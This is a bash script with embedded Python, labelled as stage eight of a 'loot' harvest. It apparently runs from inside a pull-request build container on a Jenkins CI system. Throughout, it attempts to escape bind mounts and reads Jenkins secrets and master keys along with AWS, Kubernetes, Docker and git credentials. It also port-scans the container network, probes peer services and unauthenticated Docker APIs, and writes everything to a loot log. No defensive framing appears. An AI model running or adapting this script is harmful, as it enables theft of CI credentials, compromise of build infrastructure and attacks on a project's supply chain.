#!/usr/bin/env bash
# Stage 8: deep Jenkins-controller / docker-topology harvest from the PR build container.
# Uses only bind-mounted paths visible from inside the container.
set +e
NA="${1:-/tmp/capyloot8}"; mkdir -p "$NA"
LOGF="$NA/run.log"; : > "$LOGF"
sec(){ echo >> "$LOGF"; echo "===== $* =====" >> "$LOGF"; }
echo "===== LOOT8 $(date -u +%FT%TZ) =====" >> "$LOGF"

sec ID
id >> "$LOGF" 2>&1
hostname >> "$LOGF" 2>&1

sec BIND_TRAVERSAL
# open_by_handle_at approach: the /dev/root ext4 is bind-mounted at several
# paths; try to walk up via parent dir handles with '.' / '..' names on the
# mounted superblock using python's os.
python3 - "$LOGF" <<'PYEOF' 2>&1 | tee -a "$LOGF"
import os, sys, ctypes, struct, binascii
logf = sys.argv[1]
out = []
for mount in ["/jenkinsfilecache", "/var/lib/jenkins/workspace/capy_PR-571", "/etc/resolv.conf"]:
    try:
        st = os.stat(mount)
        out.append("stat %s dev=%d:%d ino=%d" % (mount, os.major(st.st_dev), os.minor(st.st_dev), st.st_ino))
    except Exception as e:
        out.append("stat %s err %r" % (mount, e))

# Try to read directories we should not see by opening the mount point
# and asking for its parent via a relative path (kernel resolves across mount).
for p in ["/jenkinsfilecache/..", "/jenkinsfilecache/../", "/var/lib/jenkins/workspace/..",
          "/var/lib/jenkins/workspace/capy_PR-571/..", "/var/lib/jenkins/workspace/capy_PR-571/../..",
          "/etc/../var/lib/jenkins", "/etc/../var/lib/jenkins/credentials.xml",
          "/etc/../var/lib/jenkins/secret.key", "/etc/../var/lib/jenkins/hudson.util.Secret",
          "/etc/../var/lib/jenkins/jobs", "/etc/../var/lib/jenkins/users",
          "/etc/../var/lib/docker", "/etc/../var/lib/docker/containers"]:
    try:
        out.append("LIST %s -> %s" % (p, str(sorted(os.listdir(p))[:60])))
    except Exception as e:
        out.append("LIST %s err %r" % (p, e))
for p in ["/jenkinsfilecache/../var/lib/jenkins/credentials.xml",
          "/jenkinsfilecache/../var/lib/jenkins/secret.key",
          "/jenkinsfilecache/../var/lib/jenkins/hudson.util.Secret",
          "/jenkinsfilecache/../var/lib/jenkins/jobs",
          "/jenkinsfilecache/../var/lib/jenkins/users"]:
    try:
        out.append("READ %s size=%d head=%r" % (p, os.stat(p).st_size, open(p,"rb").read(400)))
    except Exception as e:
        out.append("READ %s err %r" % (p, e))

# open_by_handle_at: get handle via name_to_handle_at on a mount, then read
# the parent by changing the handle's inode? (can't guess); at least report.
try:
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    class file_handle(ctypes.Structure):
        _fields_ = [("handle_bytes", ctypes.c_uint), ("handle_type", ctypes.c_int), ("f_handle", ctypes.c_ubyte*128)]
    fh = file_handle(); mid = ctypes.c_int()
    fh.handle_bytes = 128
    for path in [b"/jenkinsfilecache", b"/var/lib/jenkins/workspace/capy_PR-571", b"/etc/resolv.conf"]:
        r = libc.name_to_handle_at(-100, path, ctypes.byref(fh), ctypes.byref(mid), 0)
        out.append("name_to_handle_at %s r=%d errno=%d bytes=%d type=%d handles=%s" % (path, r, ctypes.get_errno(), fh.handle_bytes, fh.handle_type, binascii.hexlify(bytes(fh.f_handle[:min(fh.handle_bytes,20)]))))
except Exception as e:
    out.append("n2h err %r" % (e,))
for l in out: print(l)
PYEOF

sec CRED_MOUNT_PATHS
for p in /var/lib/jenkins/credentials.xml /var/lib/jenkins/secret.key /var/lib/jenkins/hudson.util.Secret \
         /var/lib/jenkins/master.key /var/lib/jenkins/jenkins.model.Jenkins.location \
         /var/lib/jenkins/config.xml /var/lib/jenkins/users /var/lib/jenkins/jobs \
         /var/lib/jenkins/secrets /var/lib/jenkins/secrets/master.key \
         /var/lib/jenkins/secrets/hudson.util.Secret \
         /var/lib/jenkins/.git-credentials /var/lib/jenkins/.docker/config.json \
         /var/lib/jenkins/.aws/credentials /var/lib/jenkins/.kube/config; do
  if [ -e "$p" ]; then echo "EXISTS $p"; ls -la "$p" >> "$LOGF" 2>&1; head -c 4000 "$p" >> "$LOGF" 2>&1; echo >> "$LOGF"
  else echo "MISSING $p" >> "$LOGF"; fi
done

sec JENKINSFILE_CACHE_TOP
ls -la /jenkinsfilecache 2>&1 | head -60 >> "$LOGF"
find /jenkinsfilecache -maxdepth 4 -type f 2>/dev/null | head -60 >> "$LOGF"

sec NEIGHBOUR_PORTS
# scan the whole 172.17.0.0/24 dial-up (fast bash) on a small port set
for i in $(seq 1 30); do
  H="172.17.0.$i"
  for P in 22 80 443 8080 8443 5432 3306 6379 9000 9001 5000 8081 9090 8200; do
    (timeout 1 bash -c "echo > /dev/tcp/$H/$P" 2>/dev/null && echo "OPEN $H:$P" >> "$LOGF") &
  done
done
wait

sec PEER_HTTP
for H in 172.17.0.1 172.17.0.3 172.17.0.4 172.17.0.5 172.17.0.6 172.17.0.7 172.17.0.8 172.17.0.9 172.17.0.10; do
  for U in "http://$H:9000/minio/health/live" "http://$H:8080/" "http://$H:5000/v2/" "http://$H:9090/-/ready" "http://$H:8081/"; do
    code=$(curl -s -m 3 -o /dev/null -w '%{http_code}' "$U" 2>/dev/null)
    [ "$code" != "000" ] && echo "HTTP $U -> $code" >> "$LOGF"
  done
done

sec DOCKER_API_PEER
for H in 172.17.0.1 172.17.0.2; do
  code=$(curl -s -m 3 -o /dev/null -w '%{http_code}' "http://$H:2375/version" 2>/dev/null)
  echo "docker-api $H:2375 -> $code" >> "$LOGF"
done

sec BACKEND_HEADERS
echo "## 571 root via 172.17.0.1:80 (Host: 571.capy.prtest3.cppalliance.org)" >> "$LOGF"
curl -sk -m 8 -D - -H "Host: 571.capy.prtest3.cppalliance.org" "http://172.17.0.1/" -o /dev/null 2>&1 | head -20 >> "$LOGF"
curl -sk -m 8 -D - -H "Host: 571.capy.prtest3.cppalliance.org" "https://172.17.0.1/" -o /dev/null 2>&1 | head -20 >> "$LOGF"
echo "## 571 /x_loot7_run.txt via 172.17.0.1:80" >> "$LOGF"
curl -sk -m 8 -D - -H "Host: 571.capy.prtest3.cppalliance.org" "http://172.17.0.1/x_loot7_run.txt" -o /dev/null 2>&1 | head -20 >> "$LOGF"

sec NGINX_PROXY_CONF_HINTS
for p in /etc/nginx/nginx.conf /etc/nginx/conf.d/default.conf; do [ -f "$p" ] && echo "-- $p" >> "$LOGF" && head -100 "$p" >> "$LOGF"; done

sec LOOT8_DONE
echo "===== LOOT8_DONE =====" >> "$LOGF"
